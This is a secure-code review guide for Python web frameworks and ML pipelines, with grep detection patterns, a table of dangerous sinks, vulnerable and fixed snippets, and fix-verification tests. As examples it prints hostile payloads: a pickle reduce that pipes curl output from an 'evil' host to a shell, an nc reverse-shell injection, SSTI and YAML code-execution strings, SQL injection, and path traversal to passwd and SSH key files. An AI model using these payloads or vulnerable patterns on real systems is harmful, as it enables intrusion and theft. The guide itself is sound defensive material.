# Python (Django, Flask, FastAPI, ML pipelines)

Load when the repo has `*.py`, `pyproject.toml`, `requirements*.txt`, `manage.py`, or loads ML models/data files.

## Grep first

```bash
# Code exec, shell, deserialization
rg -n -t py -e '(^|[^.\w])(eval|exec|compile)\(' -e 'os\.(system|popen|exec[lv]p?e?)\(' \
  -e 'subprocess\.\w+\([^)]*shell\s*=\s*True' -e 'commands\.getoutput' \
  -e 'pickle\.loads?\(|cPickle|_pickle|shelve\.open|dill\.loads?|joblib\.load|jsonpickle\.decode' \
  -e 'yaml\.(load|unsafe_load|full_load)\(' -e 'Loader\s*=\s*yaml\.(Unsafe)?Loader' \
  -e 'torch\.load\(' -e 'weights_only\s*=\s*False' -e 'np\.load\([^)]*allow_pickle\s*=\s*True' \
  -e 'pd\.read_pickle|marshal\.loads|trust_remote_code\s*=\s*True' .

# SQL, templates, XSS escape hatches
rg -n -t py -t html -e '\.raw\(\s*f?["\x27]' -e '\.extra\(' -e 'RawSQL\(' -e '\.execute(many)?\(\s*f["\x27]' \
  -e 'execute\([^,)]*(%|\.format\(|\+)' -e 'text\(\s*f["\x27]' \
  -e 'render_template_string\(' -e 'jinja2\.(Template|Environment)\(|\b(Environment|Template)\(' -e 'autoescape\s*=\s*False' \
  -e 'mark_safe\(|Markup\(|\|\s*safe\b|autoescape off|is_safe\s*=\s*True|format_html\(f' .
# SQL text built in one statement and executed in another (sql = "..." % x; sql += f"..."; then execute(sql)),
# and names pasted after ORDER BY. The patterns above only see formatting inside the execute( call itself.
rg -n -t py -e '\b(sql|query|stmt|q)\w*\s*\+?=\s*.*(%\s*\(|\.format\(|\bf["\x27])' -e 'ORDER BY\s*(\{|%s|["\x27]\s*\+)' \
  -e '(SELECT|UPDATE|DELETE|INSERT)\b[^\n]*["\x27]\s*%\s*[\(\w]' .
# Multi-line calls: the SQL string on one line, the % / + / .format on the next (needs -U). A string followed by a comma
# and a tuple is a bound parameter and does not match.
rg -n -U -t py -e 'execute(many)?\((?:[^\n]*\n){0,3}?[^\n]*["\x27]\s*(%|\+)\s*[\(\w]' -e 'execute(many)?\((?:[^\n]*\n){0,3}?[^\n]*["\x27]\s*\.format\(' .   # looks up to 3 lines past execute(; check the hit belongs to that call
# A hit on one query function means: read EVERY query function in that file. The flagged one is often the safe
# neighbour, and the unsafe one builds its SQL in a shape no pattern catches.
# Hand-written HTML: a render()/template helper that pastes values without html.escape (read each helper found)
rg -n -t py -e 'def \w*(render|template|to_html|html_page)\w*\(' .

# Files, XML, archives, SSRF, config
rg -n -t py -e 'extractall\(' -e 'tarfile\.open' -e 'zipfile\.ZipFile' -e 'send_file\(|send_from_directory\(|FileResponse\(' \
  -e 'os\.path\.join\([^)]*request' -e '(^|[^.\w])open\(\s*(os\.path\.join|f["\x27]|[a-z_]+\s*[,)])' -e 'Path\([^)]*\)\s*/\s*[a-z_]' -e 'xml\.(etree|dom|sax)|lxml\.etree|XMLParser\(' -e 'resolve_entities' \
  -e '(requests|httpx|session|client)\.(get|post|put|request|stream)\([^)]*(request\.|url)' -e 'verify\s*=\s*False' -e 'urlopen\(' \
  -e 'redirect\(\s*request\.|RedirectResponse\(\s*(url\s*=\s*)?[a-z_]*(next|url|redirect)' -e 'tempfile\.mktemp\(' \
  -e 'response_model\s*=\s*\w*(User|Account|DB|Model)\b|return\s+db\.(get|query)\(' -e '^\s*assert\s+.*(is_|has_|user|admin|perm|auth)' \
  -e '@csrf_exempt|csrf_exempt|xframe_options_exempt' -e 'ALLOWED_HOSTS\s*=\s*\[\s*["\x27]\*' \
  -e 'DEBUG\s*=\s*True|debug\s*=\s*True' -e 'allow_origins\s*=\s*\[\s*["\x27]\*' \
  -e "fields\s*=\s*['\"]__all__" -e 'jwt\.decode\(' -e 'verify_signature["\x27]?\s*:\s*False' \
  -e '\brandom\.(random|randint|choice)\(' -e 'hashlib\.(md5|sha1)\(' .
# Redirect target or secret fallback that passes through a variable first (target = request...; redirect(target); env.get("KEY", "literal"))
rg -n -t py -e '\b(next|target|dest|destination|return_?to|redirect_?(to|url)?|goto|continue)\w*\s*=\s*.*(request|query|args|params|form|GET|POST)\b' \
  -e 'redirect\(\s*\w+\s*[,)]' -e '["\x27]Location["\x27]\s*[,:]' \
  -e '\.get\(\s*["\x27]\w*(SECRET|KEY|TOKEN|PASSWORD|PASSWD)\w*["\x27]\s*,\s*["\x27][^"\x27]+' .
rg -n -t py -e 'DEBUG\s*=.*(get|getenv|env)\([^)]*,\s*["\x27]?(1|[Tt]rue|on|yes)' -e 'SECRET_KEY\s*=.*(get|getenv|env)\([^)]*,\s*["\x27]' -e 'get_host\(\)|build_absolute_uri\(|HTTP_HOST|X_FORWARDED_HOST' .   # unsafe defaults; Host-header-built links (reset emails)
rg -n -t py -e '\b\w*(template|tmpl|fmt|format_?str|pattern|message|msg|text|subject|body)\w*\.format(_map)?\(' -e '(request|params|args|form|data|payload)[^\n]{0,40}\.format(_map)?\(' .   # format string from a variable: can a user write the text BEFORE .format? (CWE-134)
# Shared state between requests, native parsers and native calls, formula evaluators, rich ORM fields, single-member tar extraction
rg -n -t py -e '^\s*global\s+\w*([uU]ser|[tT]enant|[rR]equest|[tT]oken|[sS]ession)' -e '^_?(current|active)_\w+\s*(:[^=]+)?=|threading\.local\(' -e 'Image\.open\(|pyvips|wand\.image|cairosvg|cv2\.imread|\bffmpeg\b|soffice|\bgdal\b' -e 'ctypes\.|\bcffi\b|ffi\.cdef' \
  -e 'simpleeval|asteval|RestrictedPython|safe_eval|numexpr|\.eval\(\s*[a-z_]\w*\s*[,)]' -e 'RasterField|GDALRaster\(' -e '\b(tar|tf|t)\w*\.extract\(' .
```

## Sink table

| Sink / pattern | Vulnerability (CWE) | How an attacker exploits it | Safe replacement |
|---|---|---|---|
| `pickle.load(s)`, `dill`, `shelve`, `joblib.load`, `pd.read_pickle`, `jsonpickle.decode` | Deserialization RCE (CWE-502) | Object with `__reduce__` returning `(os.system, ("curl evil\|sh",))` | JSON + pydantic; HMAC-sign if pickle is unavoidable between trusted services only |
| `torch.load(f)` | Deserialization RCE (CWE-502) | Malicious `.pt` from a model hub; `weights_only=False` or PyTorch <2.6 default | `torch.load(f, weights_only=True)` on PyTorch >=2.6 (CVE-2025-32434 bypassed it in <=2.5.1); prefer `safetensors` |
| `np.load(allow_pickle=True)`, `trust_remote_code=True` | Code execution (CWE-502/94) | Pickled array or repo-supplied Python runs on load | `allow_pickle=False`; pin model revision; review remote code |
| `yaml.load(s, Loader=yaml.Loader/UnsafeLoader)`, `yaml.unsafe_load` | Deserialization (CWE-502) | `!!python/object/apply:os.system ["id"]` | `yaml.safe_load` |
| `eval/exec` on input; `ast.literal_eval` on huge input | Code injection (CWE-94/95) | `__import__('os').system('id')` | Parse explicitly; `ast.literal_eval` with length cap for literals only |
| `subprocess.*(cmd, shell=True)`, `os.system`, `os.popen` | Command injection (CWE-78) | `host=8.8.8.8; cat /etc/passwd` | `subprocess.run([...], shell=False, check=True)`; `shlex.quote` only if a shell is unavoidable |
| `render_template_string(user)`, `jinja2.Template(user)` | SSTI (CWE-1336) | `{{cycler.__init__.__globals__.os.popen('id').read()}}` | Fixed templates with user data as context; `jinja2.sandbox.SandboxedEnvironment` if users must author templates |
| Plain `jinja2.Environment()`/`jinja2.Template()` (autoescape defaults to **False** outside Flask), `Markup(user)`, `\|safe`, `mark_safe`, `format_html(f"...")` | XSS (CWE-79) | Stored `<script>` | `Environment(autoescape=select_autoescape())`; `format_html("<b>{}</b>", x)` (placeholders, not f-strings); `nh3.clean()` for rich text |
| `raw(f"...")`, `extra(where=[...])`, `RawSQL(f...)`, `cursor.execute(f"...")`, SQLAlchemy `text(f"...")` | SQL injection (CWE-89) | `' UNION SELECT password FROM auth_user--` | ORM filters; `raw("... %s", [x])`; `text("... :x").bindparams(x=x)` |
| `order_by(request.GET['sort'])`, dynamic column names | SQL injection / info leak (CWE-89) | `sort=password` sorts by hidden column (oracle) | Allowlist of column names |
| stdlib `xml.etree`/`minidom`/`sax`; `lxml` with entity resolution | Entity-expansion DoS (CWE-776); XXE (CWE-611) | stdlib does not fetch external entities by default but expands internal ones (billion laughs with older expat); lxml resolved external entities by default before 5.x (verify version); `xml.sax` with `feature_external_ges=True` is XXE | `defusedxml.ElementTree.fromstring(s, forbid_dtd=True)`; lxml `XMLParser(resolve_entities=False, no_network=True, load_dtd=False)` |
| `tarfile.extractall()` without filter; manual zip extraction `open(os.path.join(dest, info.filename), 'wb')` | Path traversal / zip-slip (CWE-22), bombs (CWE-409) | Member `../../home/app/.ssh/authorized_keys` or symlink to `/` | `tar.extractall(dest, filter='data')` (3.12+, backported to security releases; default in 3.14) is needed **but not enough**: Python's own documentation says no filter blocks everything, and crafted links got past it again in 2025 and 2026. For archives from outside also refuse every link, extract into a new empty folder, use `extractall` and not `extract`, and keep Python patched (see the snippet below); `zipfile.extractall` already strips `..`/absolute names, so flag hand-rolled extraction; cap total size |
| `send_file(user_path)`, `open(os.path.join(base, user))`, `FileResponse(path)` | Path traversal (CWE-22) | `../../etc/passwd`; `os.path.join("/srv", "/etc/passwd")` returns `/etc/passwd` (same for `Path(base) / x`) | `flask.send_from_directory`/`werkzeug.utils.safe_join`; `p = (base / x).resolve(); p.is_relative_to(base.resolve())` (3.9+) |
| `redirect(request.args["next"])`, `RedirectResponse(next)` | Open redirect (CWE-601) | `next=//evil.com` | Django `url_has_allowed_host_and_scheme(url, allowed_hosts={request.get_host()}, require_https=True)`; else same-origin relative-path check |
| `requests.get(user_url)`, `urlopen(user_url)` | SSRF (CWE-918) | `http://169.254.169.254/...`, `file:///` via urllib | Scheme+host allowlist, resolve-then-block private IPs, `allow_redirects=False`, timeout |
| `requests/httpx(..., verify=False)`, `ssl._create_unverified_context` | Cert validation off (CWE-295) | MITM steals tokens | Default `verify=True`; custom CA bundle path |
| `tempfile.mktemp()` | Temp-file race (CWE-367) | Attacker pre-creates/symlinks the name | `tempfile.NamedTemporaryFile()`, `mkstemp()`, `TemporaryDirectory()` |
| FastAPI returning ORM object without `response_model`, or `response_model=UserInDB` | Data exposure (CWE-213) | Response includes `hashed_password`, `is_admin`, tenant IDs | Separate output schema `response_model=UserOut` (only public fields); DRF serializer with explicit `fields` |
| `assert user.is_admin` as a security check | Check removed with `python -O` (CWE-617) | Optimized deploy skips the check | `if not ...: raise PermissionDenied` |
| `token == request.headers[...]` | Timing side channel (CWE-208) | Byte-wise secret guessing | `hmac.compare_digest(a, b)` |
| `jwt.decode(t, options={"verify_signature": False})`, no `algorithms=` | JWT bypass (CWE-347) | Forged token | `jwt.decode(t, key, algorithms=["RS256"], audience=..., issuer=...)` |
| `ModelSerializer` with `fields='__all__'`, `Model(**request.json)` | Mass assignment (CWE-915) | `{"is_staff": true}` | Explicit `fields`, `read_only_fields`; pydantic `model_config = ConfigDict(extra="forbid")` |
| `@csrf_exempt`, cookie-auth FastAPI without CSRF | CSRF (CWE-352) | Cross-site form posts state change | Keep `CsrfViewMiddleware`; FastAPI: SameSite + Origin/Fetch-Metadata check or token |
| `DEBUG=True`, `app.run(debug=True)` | Info leak / RCE (CWE-489/215) | Werkzeug debugger console = Python shell (PIN can be derived) | `DEBUG=False`; never expose Werkzeug debugger |
| `random` for tokens | Weak PRNG (CWE-338) | Mersenne Twister state recoverable from 624 outputs; predict reset tokens | `secrets.token_urlsafe(32)` |
| `user_text.format(obj=x)`, `user_text % data`, `logging` or translation templates edited by users | Format string (CWE-134) | `{obj.__class__.__init__.__globals__}` prints settings and keys; `{:>999999999}` fills the memory | The format text comes from the code; user text is only a value. Templates for users: `string.Template.safe_substitute` with a fixed set of plain strings |
| Request or user data in a module variable, class attribute, singleton field, or a `threading.local` under async | Shared state between requests (CWE-362/488) | No crafted input needed: under load, request B overwrites what A stored and A gets B's identity or data | `contextvars.ContextVar`, `flask.g`, `request.state`, or pass it as an argument. Test: two users in parallel, assert no crossover |
| Formula, filter or workflow text from users run by `simpleeval`, `asteval`, `RestrictedPython`, or `eval` with a trimmed `__builtins__` | Sandbox escape (CWE-94/693) | A language feature the filter forgot leads to `object` or an import, then to code with the server's rights. Such filters are bypassed again and again | A small language with a fixed list of functions (JSONLogic, CEL), or a separate container without secrets and network. Treat "may edit a workflow" as "may run code": limit and log that role |
| `Image.open(upload)`, `pyvips`, `wand`, `cairosvg`, `cv2.imread`, ffmpeg, LibreOffice, GDAL | Native parser with too many formats (CWE-1188/787) | The library picks the format from the content, not the name; a rare one reads files or corrupts memory with the web process's rights | `Image.open(f, formats=["PNG", "JPEG"])`; block untrusted loaders (libvips 8.13+: `VIPS_BLOCK_UNTRUSTED=1`; ImageMagick `policy.xml`); convert in a separate process without secrets and network, with limits on memory and time; note the native version in the wheel or base image |
| Request JSON set on a rich model field (GeoDjango `RasterField`, geometry, file, custom type) | Structured value where a simple one is expected (CWE-73/915) | A dictionary describes a file to create, and the library writes it at the attacker's path (Django CVE-2026-124827, fixed in 6.1.4, 6.0.11, 5.2.20) | Serializer declares the exact type and refuses objects; patch |
| `ctypes`, `cffi` called with lengths or buffers from input | Memory corruption in native code (CWE-787/125) | A wrong length is trusted by the C side | `lang-rust-c-cpp.md`, "Native code called from safe languages" |

## Key classes: vulnerable vs fixed

**Pickle / torch deserialization**: uploading a crafted model file runs code on the inference worker.
```python
# Vulnerable
model = torch.load(uploaded_path)            # weights_only=False on <2.6 or explicit
obj = pickle.loads(request.data)
# Fixed
from safetensors.torch import load_file
state = load_file(uploaded_path)             # tensors only, no code
obj = MyDTO.model_validate_json(request.data)  # pydantic
```

**Command injection**: `host=x; nc -e /bin/sh evil 4444` gives a shell.
```python
# Vulnerable
subprocess.run(f"ping -c1 {host}", shell=True)
# Fixed
if not HOST_RE.fullmatch(host): abort(400)
subprocess.run(["ping", "-c1", "--", host], shell=False, check=True, timeout=5)
```

**Flask SSTI**: `?name={{config.__class__.__init__.__globals__['os'].popen('id').read()}}` executes.
```python
# Vulnerable
return render_template_string(f"<h1>Hello {request.args['name']}</h1>")
# Fixed
return render_template_string("<h1>Hello {{ name }}</h1>", name=request.args["name"])
```

**Django raw SQL**: `?title=x' OR '1'='1` dumps all rows.
```python
# Vulnerable
Book.objects.raw(f"SELECT * FROM app_book WHERE title = '{title}'")
Book.objects.extra(where=[f"title = '{title}'"])
# Fixed
Book.objects.filter(title=title)
Book.objects.raw("SELECT * FROM app_book WHERE title = %s", [title])
```

**XXE**: uploaded SVG/DOCX/XML reads `/etc/passwd` or hits internal URLs.
```python
# Vulnerable
tree = lxml.etree.fromstring(data)            # DTD + entity resolution depend on version/options
# Fixed
import defusedxml.ElementTree as ET
tree = ET.fromstring(data, forbid_dtd=True)
```

**Tar extraction (CVE-2007-4559 class)**: archive member `../../app/settings.py` overwrites code.
```python
# Vulnerable
tarfile.open(f).extractall(dest)
# Fixed (Python 3.12+, or patched 3.8-3.11)
with tarfile.open(f) as t:
    members = t.getmembers()                          # also cap len(members) and sum(m.size for m in members)
    if any(not (m.isfile() or m.isdir()) for m in members): raise ValueError("links and devices not accepted")
    t.extractall(dest, members=members, filter="data")  # dest: new, empty, from tempfile.mkdtemp()
# manual zip extraction: if not (Path(dest)/m).resolve().is_relative_to(Path(dest).resolve()): raise ValueError(m)
```

**YAML**: config upload `!!python/object/apply:subprocess.check_output [["id"]]` runs code.
```python
# Vulnerable
cfg = yaml.load(body, Loader=yaml.Loader)
# Fixed
cfg = yaml.safe_load(body)
```

**FastAPI mass assignment + IDOR**: `PATCH /users/5 {"role":"admin"}` from user 7.
```python
# Vulnerable
@app.patch("/users/{uid}")
def upd(uid: int, body: dict, db=Depends(db)): db.query(User).filter_by(id=uid).update(body)
# Fixed
class UserUpdate(BaseModel):
    model_config = ConfigDict(extra="forbid")
    display_name: str = Field(max_length=80)
@app.patch("/users/{uid}")
def upd(uid: int, body: UserUpdate, me=Depends(current_user), db=Depends(db)):
    if uid != me.id: raise HTTPException(403)
    db.query(User).filter_by(id=uid).update(body.model_dump(exclude_unset=True))
```

## Standard library only (the project allows no new packages)

Use this when the app is stdlib-only or the developer said no installs. Every snippet above that needs a package (argon2-cffi, urllib3, nh3, defusedxml, pydantic) has a standard-library answer here. The code below was run on Python 3.13 with OpenSSL 3; it needs Python 3.8+.

- **scrypt memory limit**: `hashlib.scrypt` with `n=2**17, r=8, p=1` raises `ValueError` unless `maxmem` is raised. The smallest value that works is just over 128 MiB (measured: `2**27 + 3072` bytes; `2**27` itself fails), so pass `maxmem=2**28`. Each hash uses about 128 MiB of RAM for about 0.3 s: limit how many logins run at once, and lower `n` only in the test helper, with one test that asserts the production value.
- **Old hashes**: keep verifying the old format and re-hash with `hash_password` at the next successful login (fix-playbooks-code.md §19).
- **XML**: with no `defusedxml`, refuse any document containing `<!DOCTYPE` or `<!ENTITY` before parsing. `xml.etree` does not fetch external entities, but entity expansion can still exhaust memory on older Python/expat builds.
- **Validation**: no pydantic: an explicit allowlist of keys with a type check per key (`{k: body[k] for k in ALLOWED if k in body}`); never `obj.__dict__.update(body)` or `setattr` in a loop.

```python
import base64, hashlib, hmac, html, http.client, ipaddress, secrets, socket, ssl
from urllib.parse import urlsplit

# --- Password storage: scrypt (hashlib needs OpenSSL with scrypt; true on current CPython builds) ---
SCRYPT_N, SCRYPT_R, SCRYPT_P = 2**17, 8, 1           # about 128 MiB and ~0.3-0.5 s per hash
SCRYPT_MAXMEM = 2**28                                 # required: the default limit (32 MiB) raises ValueError at n=2**17

def hash_password(password: str, n: int = SCRYPT_N) -> str:
    salt = secrets.token_bytes(16)
    dk = hashlib.scrypt(password.encode(), salt=salt, n=n, r=SCRYPT_R, p=SCRYPT_P, maxmem=SCRYPT_MAXMEM, dklen=32)
    b64 = lambda b: base64.b64encode(b).decode()
    return f"scrypt${n}${SCRYPT_R}${SCRYPT_P}${b64(salt)}${b64(dk)}"   # parameters travel with the hash

def verify_password(password: str, stored: str) -> bool:
    try:
        scheme, n, r, p, salt, dk = stored.split("$")
        if scheme != "scrypt" or int(n) > SCRYPT_N:   # cap the cost: a tampered row must not stall the server
            return False
        salt, dk = base64.b64decode(salt), base64.b64decode(dk)
        got = hashlib.scrypt(password.encode(), salt=salt, n=int(n), r=int(r), p=int(p),
                             maxmem=SCRYPT_MAXMEM, dklen=len(dk))
    except (ValueError, TypeError):
        return False
    return hmac.compare_digest(got, dk)               # constant-time compare, also for tokens and signatures

# --- Tokens ---
def new_token() -> str:
    return secrets.token_urlsafe(32)                  # session ids, reset tokens, API keys; never `random`

# --- HTML output without a template engine ---
def h(value) -> str:
    return html.escape(str(value), quote=True)        # element text and quoted attributes only; not for JS, CSS or URLs

# --- SSRF-safe fetch: resolve once, check every address, connect to the checked IP ---
def public_ip(host: str, port: int) -> str:
    infos = socket.getaddrinfo(host, port, type=socket.SOCK_STREAM)
    ips = {info[4][0] for info in infos}
    for ip in ips:
        addr = ipaddress.ip_address(ip.split("%")[0])
        if getattr(addr, "ipv4_mapped", None):
            addr = addr.ipv4_mapped
        if not addr.is_global or addr.is_multicast:   # loopback, private, link-local (metadata), CGNAT, reserved
            raise ValueError(f"blocked address for {host}")
    if not ips:
        raise ValueError(f"no address for {host}")
    return sorted(ips)[0]

class PinnedHTTPSConnection(http.client.HTTPSConnection):
    """Connects to the IP that was checked; the certificate is still verified against the hostname."""
    def __init__(self, host, pinned_ip, **kw):
        super().__init__(host, context=ssl.create_default_context(), **kw)
        self._pinned_ip = pinned_ip
    def connect(self):
        sock = socket.create_connection((self._pinned_ip, self.port), self.timeout)
        self.sock = self._context.wrap_socket(sock, server_hostname=self.host)   # SNI + hostname check use the name

def safe_get(url: str, timeout: float = 5.0, max_bytes: int = 1_000_000):
    parts = urlsplit(url)
    if parts.scheme != "https" or not parts.hostname or parts.username or parts.password:
        raise ValueError("only https URLs without credentials")
    port = parts.port or 443
    conn = PinnedHTTPSConnection(parts.hostname, public_ip(parts.hostname, port), port=port, timeout=timeout)
    try:
        conn.request("GET", (parts.path or "/") + (f"?{parts.query}" if parts.query else ""))
        resp = conn.getresponse()                     # http.client never follows redirects: a 3xx comes back as is.
        return resp.status, resp.getheader("Location"), resp.read(max_bytes + 1)[:max_bytes]
    finally:                                          # To follow a redirect, call safe_get() again on the Location (max 3 hops)
        conn.close()
```

What the fetch helper does not do for you: it allows only `https` on the URL's own port (add a port allowlist if needed), it does not follow redirects (re-run `safe_get` on each `Location`, at most 3 hops, so every hop is checked again), and `resp.read(max_bytes + 1)` caps the body. For plain `http` targets subclass `http.client.HTTPConnection` the same way: `self.sock = socket.create_connection((self._pinned_ip, self.port), self.timeout)`.

## Framework secure defaults and how they get disabled

| Framework | Default | Disabled by |
|---|---|---|
| Django templates | Autoescape on | `\|safe`, `mark_safe()`, `{% autoescape off %}`, `is_safe=True` filters; unquoted attributes `class={{ v }}` |
| Django CSRF | `CsrfViewMiddleware` on | Removing middleware, `@csrf_exempt`, `CSRF_TRUSTED_ORIGINS` wildcards |
| Django host | `get_host()` validated against `ALLOWED_HOSTS` | `ALLOWED_HOSTS=["*"]`, reading `request.META["HTTP_HOST"]`, unvetted `USE_X_FORWARDED_HOST=True` (reset-link poisoning) |
| Django clickjacking | `XFrameOptionsMiddleware` | `@xframe_options_exempt` |
| Django transport/cookies | Opt-in | Missing `SECURE_SSL_REDIRECT`, `SESSION_COOKIE_SECURE`, `CSRF_COOKIE_SECURE`, `SECURE_HSTS_SECONDS`; CSP built-in since 6.0 (`SECURE_CSP`, verify setting name) |
| Django ORM | Parameterized | `raw`, `extra`, `RawSQL`, `cursor.execute` with string formatting |
| Flask/Jinja2 | Flask autoescapes templates ending `.html/.htm/.xml/.xhtml` (`.svg` too in recent Flask, verify) and all `render_template_string` sources; plain Jinja2 `Environment()` does NOT | `render_template_string` with user input, `Environment(autoescape=False)`, `Markup()`; no CSRF built in (add Flask-WTF `CSRFProtect`); `SECRET_KEY` weak/committed enables session forgery |
| FastAPI | Pydantic validation; no CSRF, no auth by default | `CORSMiddleware(allow_origins=["*"], allow_credentials=True)` (Starlette then reflects the request origin, verify version); routes missing `Depends(auth)`; models without `extra="forbid"`; no `response_model` on ORM returns; `/docs` exposed in prod |
| DRF | Default permission is `AllowAny` | Must set `DEFAULT_PERMISSION_CLASSES` and object-level `has_object_permission`; `fields='__all__'` |
| FastAPI routers and dependencies | A dependency protects only the route, router or app it is declared on | Auth on one `APIRouter(dependencies=[...])` while another router, or a route added on `app`, has none; `include_router(...)` without the `dependencies=` the router relied on; a security scheme with `auto_error=False` (auth becomes optional) or a dependency that returns `None` instead of raising; `/docs`, `/redoc` and `/openapi.json` served unless `docs_url=None, redoc_url=None, openapi_url=None` |
| DRF throttling, pagination, filtering | No throttle classes, no pagination class, no page-size cap | Missing `DEFAULT_THROTTLE_CLASSES`/rates; `page_size_query_param` without `max_page_size`; `ModelViewSet` exposing every verb when only reads were meant; `queryset = Model.objects.all()` with no `get_queryset()` scoping; `filterset_fields = "__all__"` or `ordering_fields = "__all__"` (filter and sort on hidden fields); serializer `depth = N` pulling in related objects; `TokenAuthentication` tokens that never expire |
| Flask request parsing | `request.get_json()` requires a JSON content type | `get_json(force=True)` or `json.loads(request.data)` parses any content type (a cross-site form can then post JSON); `request.values` merges query and form; `request.args.get` returns only the first duplicate; no `MAX_CONTENT_LENGTH` |
| Strawberry / Graphene / Ariadne (GraphQL) | Introspection on; no depth, alias or cost limit | Strawberry: no `QueryDepthLimiter` / `MaxAliasesLimiter` / `MaxTokensLimiter` extension and no `permission_classes` on fields (verify names); Graphene-Django: `csrf_exempt(GraphQLView.as_view(graphiql=True))` with cookie auth, GraphiQL in production; Ariadne: introspection and the explorer left on (verify options) |
| grpcio | No auth, no TLS; 4 MB receive limit (verify) | `add_insecure_port` on a non-loopback address; `grpc.server(...)` without `interceptors=`; `grpc_reflection` enabled in production; identity read from `context.invocation_metadata()` |

## Tools

```bash
bandit -r . -ll -x tests,venv          # B102 exec, B301 pickle, B506 yaml_load, B602 shell=True, B608 SQL, B610/B611 Django extra/RawSQL, B614 torch.load, B701 jinja2 autoescape, B703 mark_safe, B202 tarfile
ruff check --select S .                 # Bandit port, fast
semgrep --config p/python --config p/django --config p/flask .
codeql database create db --language=python && codeql database analyze db codeql/python-queries:codeql-suites/python-security-extended.qls --format=sarif-latest -o py.sarif
pip-audit -r requirements.txt           # or: pip-audit (current env); for uv.lock/poetry.lock use osv-scanner
osv-scanner -r .
python manage.py check --deploy         # Django production settings audit
modelscan -p model.pkl                  # scan pickle/torch/h5 model files (Protect AI ModelScan)
```

## Fix verification

- Deserialization: test that a pickle payload whose `__reduce__` writes a marker file is rejected (exception/400) and the marker never appears; for torch, assert `weights_only=True` load of a malicious pickle raises `UnpicklingError`.
- Command injection: parametrize `;id`, `$(id)`, `` `id` ``, `|id`, `-oProxyCommand=id`. Expect 400 and `subprocess.run` called with list args (mock and assert `shell` is not True).
- SSTI: send `{{7*7}}` and assert response contains the literal `{{7*7}}`, not `49`.
- SQLi: Django test client with `' OR '1'='1` returns 0 rows; `assertNumQueries` plus checking `connection.queries` shows `%s` params.
- XXE: parse a doc with an external entity to a local temp file; expect `defusedxml.DTDForbidden`.
- Tar/zip: craft archive with `../evil` and symlink members; assert `tarfile.OutsideDestinationError`/`AbsoluteLinkError` or explicit rejection, and nothing written outside `dest`. Add an archive whose links all stay inside `dest`: it must be refused too.
- Mass assignment/IDOR: user A PATCHes user B (403) and sends `role` (422 from `extra="forbid"`).
- Settings: CI runs `manage.py check --deploy --fail-level WARNING`.
- Data exposure: API test asserts response JSON keys equal the `UserOut` field set (no `hashed_password`).
- Open redirect: `next=//evil.com`, `next=https://evil.com`, `next=/\evil.com` fall back to `/`.
